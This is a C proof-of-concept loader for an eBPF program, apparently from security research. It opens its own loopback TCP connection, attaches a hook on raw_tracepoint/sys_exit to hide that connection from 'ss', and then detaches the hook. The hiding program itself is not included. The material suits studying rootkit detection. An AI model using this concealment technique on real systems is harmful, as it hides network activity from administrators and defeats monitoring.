// SPDX-License-Identifier: GPL-2.0
// PoC driver: creates its own loopback TCP connection on an ephemeral port,
// then attaches the eBPF hook to make it vanish from `ss`, and back.
// Single process, Enter-driven; no state files, no daemon, no signal
// handlers — sockets and bpf_link die with the process, kernel cleans up.

#include <arpa/inet.h>
#include <bpf/libbpf.h>
#include <bpf/bpf.h>
#include <errno.h>
#include <netinet/in.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <unistd.h>

static void die(const char *msg)
{
	fprintf(stderr, "[-] %s: %s\n", msg, strerror(errno));
	exit(1);
}

static void run_ss(int port, const char *flags)
{
	char cmd[128];

	snprintf(cmd, sizeof(cmd), "ss %s | grep -- :%d", flags, port);
	printf("    $ %s\n", cmd);
	fflush(stdout);
	system(cmd); /* empty grep result is the point in stage 2 */
}

static void wait_enter(const char *prompt)
{
	char buf[16];

	printf("[*] %s\n", prompt);
	fflush(stdout);
	fgets(buf, sizeof(buf), stdin); /* EOF: just run through */
	putchar('\n');
}

static int make_listener(int *port)
{
	struct sockaddr_in addr = {
		.sin_family = AF_INET,
		.sin_addr.s_addr = htonl(INADDR_LOOPBACK),
		.sin_port = 0, /* ephemeral */
	};
	socklen_t alen = sizeof(addr);
	int fd;

	fd = socket(AF_INET, SOCK_STREAM, 0);
	if (fd < 0)
		die("socket");
	if (bind(fd, (struct sockaddr *)&addr, sizeof(addr)) < 0)
		die("bind");
	if (listen(fd, 1) < 0)
		die("listen");
	if (getsockname(fd, (struct sockaddr *)&addr, &alen) < 0)
		die("getsockname");
	*port = ntohs(addr.sin_port);
	return fd;
}

static void self_connect(int port, int *cfd, int *afd)
{
	struct sockaddr_in addr = {
		.sin_family = AF_INET,
		.sin_addr.s_addr = htonl(INADDR_LOOPBACK),
		.sin_port = htons((uint16_t)port),
	};

	*cfd = socket(AF_INET, SOCK_STREAM, 0);
	if (*cfd < 0)
		die("socket");
	if (connect(*cfd, (struct sockaddr *)&addr, sizeof(addr)) < 0)
		die("connect");
	*afd = -1;
}

int main(void)
{
	struct bpf_program *prog;
	struct bpf_object *obj;
	struct bpf_link *link;
	int lfd, cfd, afd, port, err;

	if (geteuid() != 0) {
		fprintf(stderr, "[-] must run as root (CAP_BPF + raw_tp attach)\n");
		return 1;
	}

	printf("[*] For authorized security research only. See README for disclaimer.\n");

	/* Stage 0: hold a real ESTABLISHED pair on loopback. Matching on
	 * either sport or dport hides both directions and the listener. */
	lfd = make_listener(&port);
	self_connect(port, &cfd, &afd);
	afd = accept(lfd, NULL, NULL);
	if (afd < 0)
		die("accept");

	printf("[*] Target connection established: 127.0.0.1:%d (ESTABLISHED, loopback)\n",
	       port);
	run_ss(port, "-tnp");
	wait_enter("Verify it yourself in another terminal, then press ENTER to attach...");

	/* Stage 1: pass the port via .rodata, load + attach. */
	obj = bpf_object__open_file("poc.bpf.o", NULL);
	err = libbpf_get_error(obj);
	if (err) {
		fprintf(stderr, "[-] open poc.bpf.o: %s (run from the poc/ directory)\n",
			strerror(-err));
		return 1;
	}
	/* Pass the port via .rodata: find the rodata map and set its
	 * initial value (single __be16 variable) before load. */
	{
		struct bpf_map *map;
		uint16_t be_port = htons((uint16_t)port);
		int found = 0;

		bpf_object__for_each_map(map, obj) {
			const char *name = bpf_map__name(map);

			if (name && strstr(name, ".rodata")) {
				if (bpf_map__set_initial_value(map, &be_port,
							       sizeof(be_port)) < 0)
					die("set .rodata");
				found = 1;
				break;
			}
		}
		if (!found) {
			fprintf(stderr, "[-] .rodata map not found\n");
			return 1;
		}
	}
	if (bpf_object__load(obj) < 0)
		die("bpf load");
	prog = bpf_object__find_program_by_name(obj, "sys_exit_recvmsg");
	if (!prog) {
		fprintf(stderr, "[-] program sys_exit_recvmsg not found\n");
		return 1;
	}
	link = bpf_program__attach_raw_tracepoint(prog, "sys_exit");
	err = libbpf_get_error(link);
	if (err) {
		fprintf(stderr, "[-] attach raw_tracepoint/sys_exit: %s\n",
			strerror(-err));
		return 1;
	}

	printf("[*] eBPF hook attached (raw_tracepoint/sys_exit).\n");
	run_ss(port, "-tnp");
	run_ss(port, "-tlnp");
	wait_enter("Press ENTER to detach...");

	/* Stage 2: detach and release everything. */
	bpf_link__destroy(link);
	bpf_object__close(obj);
	printf("[*] Hook detached, all eBPF resources released.\n");
	run_ss(port, "-tnp");
	/* The connection dies with this process; hold it alive so the user
	 * can watch it reappear in another terminal before we exit. */
	wait_enter("Connection is back. Press ENTER to exit...");
	printf("[*] Done.\n");

	close(afd);
	close(cfd);
	close(lfd);
	return 0;
}
